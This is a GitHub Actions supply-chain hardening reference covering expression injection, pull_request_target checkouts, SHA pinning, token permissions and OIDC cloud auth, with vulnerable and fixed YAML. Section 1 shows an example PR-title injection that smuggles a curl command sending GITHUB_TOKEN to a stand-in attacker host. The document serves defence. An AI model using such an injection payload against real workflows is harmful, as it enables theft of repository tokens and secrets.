# GitHub Actions Supply-Chain Hardening Reference

This reference covers the primary CI/CD attack paths in GitHub Actions and the exact remediation patterns used to neutralize them.

---

## 1. Expression Injection in `run:` Blocks (`GHA-SEC-001`)

### Failure Mode
GitHub Actions evaluates `${{ ... }}` expressions **before** passing the rendered string to the shell (`bash`, `sh`, `pwsh`). If an expression originates from untrusted user input (PR title, issue body, comment body, branch name, commit message), an attacker can break out of quotes and inject arbitrary shell commands, exfiltrating `GITHUB_TOKEN` or repository secrets.

### Untrusted Event Contexts (Never Interpolate Directly in `run:`)
- `github.event.issue.title`, `github.event.issue.body`
- `github.event.pull_request.title`, `github.event.pull_request.body`
- `github.event.pull_request.head.ref`, `github.event.pull_request.head.label`
- `github.event.comment.body`, `github.event.review.body`, `github.event.review_comment.body`
- `github.event.discussion.title`, `github.event.discussion.body`
- `github.event.commits[*].message`, `github.event.commits[*].author.email`, `github.event.head_commit.message`
- `github.event.workflow_run.head_branch`, `github.event.workflow_run.head_commit.message`
- `github.head_ref`

### Vulnerable vs. Hardened Pattern

**Vulnerable (attacker sets PR title to `a"; curl -s https://evil.example/?t=$GITHUB_TOKEN #`):**
```yaml
- name: Print PR title
  run: echo "Checking PR: ${{ github.event.pull_request.title }}"
```

**Hardened (bind expression to `env:`, reference double-quoted shell variable):**
```yaml
- name: Print PR title
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: printf 'Checking PR: %s\n' "$PR_TITLE"
```

Why this works: Environment variables are passed directly into the process environment block without shell evaluation, so shell metacharacters (`$()`, `` ` ``, `;`, `|`, `"`) inside `PR_TITLE` remain literal data when referenced as `"$PR_TITLE"`.

---

## 2. The `pull_request_target` "Pwn Request" Pitfall (`GHA-SEC-002`)

### Failure Mode
Unlike `pull_request` (which runs fork PRs with a read-only token and no secrets), `pull_request_target` runs in the context of the **base repository** with a read/write `GITHUB_TOKEN` and access to repository secrets.

If a `pull_request_target` workflow checks out the untrusted PR head (`ref: ${{ github.event.pull_request.head.sha }}` or `head.ref`) and executes any code from that checkout (`npm ci`, `pytest`, `Makefile`, pre-commit hooks, linters, setup scripts), any external fork contributor can steal secrets or push malicious commits to `main`.

### What `actions/checkout` Blocks, and What It Doesn't
Since v7.0.0 (June 2026), `actions/checkout` refuses to check out fork PR code in `pull_request_target` workflows, and in `workflow_run` workflows triggered by a `pull_request*` event. GitHub [backported this](https://blog.github.com/changelog/2026-06-18-safer-pull_request_target-defaults-for-github-actions-checkout/) to the other supported major versions (not v1) in July 2026. It does **not** protect:

- **Older exact pins.** A SHA, minor or patch pin from before the change (for example `v4.2.2`) keeps the old behavior until you upgrade it. Floating major tags such as `@v4` got the change automatically.
- **Checkouts in `run:`.** `gh pr checkout`, or `git fetch` followed by `git checkout`, still puts fork code in the workspace. The analyzer reports these as `GHA-SEC-002`.
- **Other privileged events**, such as `issue_comment`. The analyzer doesn't check these either, so review them by hand.
- **Steps that opt out** with `allow-unsafe-pr-checkout: true`. Treat this as a deliberate security decision and review it.

### Remediation Patterns

1. **Preferred — Switch to `pull_request`:** Use `on: pull_request` whenever the workflow runs tests, linters, or builds.
2. **If privileged PR commenting/labeling is needed — Split into two workflows (`pull_request` + `workflow_run`):**
   - Workflow 1 (`pull_request`): Builds/tests untrusted code with zero secrets and uploads a **data-only** artifact (e.g., JSON report, coverage number).
   - Workflow 2 (`workflow_run`): Downloads the artifact, strictly validates/parses the data (never executing scripts from the artifact), and posts the PR comment using the privileged token.
3. **If the job only needs to know what changed:** use `gh pr diff`, or `git fetch` followed by `git diff`, without checking the PR out.

---

## 3. Immutable 40-Character SHA Pinning (`GHA-SEC-003`)

### Failure Mode
Git tags (like `@v4`) and branches (like `@main`) are **mutable pointers**. If an upstream action repository or maintainer account is compromised (as happened in real-world supply-chain incidents like `tj-actions/changed-files` in March 2025), attackers silently re-point `@v4` to a malicious commit that dumps runner memory/secrets into workflow logs.

### Hardened Pattern
Pin every external `uses:` action to its full 40-character commit SHA and keep the human-readable tag as a trailing comment:
```yaml
- uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
- uses: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020 # v4.4.0
```

### Automating SHA Updates with Dependabot
Keep SHA-pinned actions fresh without manual lookup by adding `.github/dependabot.yml`:
```yaml
version: 2
updates:
  - package-ecosystem: "github-actions"
    directory: "/"
    schedule:
      interval: "weekly"
    groups:
      github-actions:
        patterns:
          - "*"
```
Dependabot understands `# vX.Y.Z` comments and opens PRs updating both the commit SHA and the version comment.

---

## 4. Least-Privilege `GITHUB_TOKEN` Permissions (`GHA-SEC-004`)

### Failure Mode
Older repositories or org defaults often grant broad read/write `GITHUB_TOKEN` permissions automatically. Setting `permissions: write-all` is equally dangerous: any compromised step or transitive npm/PyPI dependency running in CI can modify repo contents, create releases, or poison GitHub Packages.

### Hardened Default Pattern
Always set a restrictive top-level `permissions:` block and elevate individual jobs only for the exact scope needed:

```yaml
permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    # Inherits contents: read only
    steps: ...

  publish-image:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write
      id-token: write
    steps: ...
```

### Scope Minimums Matrix
| Use Case | Minimum Required `permissions:` |
|----------|---------------------------------|
| Build, lint, unit tests | `contents: read` |
| Comment on PRs | `contents: read`, `pull-requests: write` |
| Upload SARIF / CodeQL | `contents: read`, `security-events: write` |
| Publish container to GHCR | `contents: read`, `packages: write` |
| Cloud OIDC federation (AWS/GCP/Azure) | `contents: read`, `id-token: write` |
| Create GitHub Release | `contents: write` (on release job only) |
| Zero token access needed | `permissions: {}` |

---

## 5. OIDC Short-Lived Cloud Auth vs. Static Long-Lived Keys (`GHA-SEC-005`)

### Failure Mode
Hardcoding API keys/tokens in workflow YAML (`GHA-SEC-005`) exposes credentials to anyone with repo read access and persists them in git history forever. Even storing static IAM keys (`AWS_ACCESS_KEY_ID` / `AWS_SECRET_ACCESS_KEY`) in GitHub Secrets creates long-lived credential rotation burdens and blast-radius risk if exfiltrated.

### Hardened Pattern: Cloud OIDC Federation
Replace static cloud keys with short-lived OIDC tokens scoped to a specific repo, branch, or GitHub Environment:

```yaml
permissions:
  contents: read
  id-token: write

steps:
  - name: Configure AWS credentials via OIDC
    uses: aws-actions/configure-aws-credentials@e3dd6a429d7300a6a4c196c26e071d42e0343502 # v4.0.2
    with:
      role-to-assume: arn:aws:iam::123456789012:role/github-actions-deploy
      aws-region: us-east-1
```

In AWS IAM trust policy, strictly restrict the `sub` claim:
```json
"StringEquals": {
  "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
  "token.actions.githubusercontent.com:sub": "repo:org-name/repo-name:environment:production"
}
```

### Immediate Remediation for Exposed Literals (`GHA-SEC-005`)
1. **Revoke and rotate** the exposed token/key immediately (removing it in a new commit does not scrub git history).
2. Store the newly rotated credential in **GitHub Actions Secrets** (or Environment Secrets with required reviewers for production).
3. Reference it via `${{ secrets.MY_SECRET }}` scoped only to the exact step that requires it—never in top-level workflow `env:`.
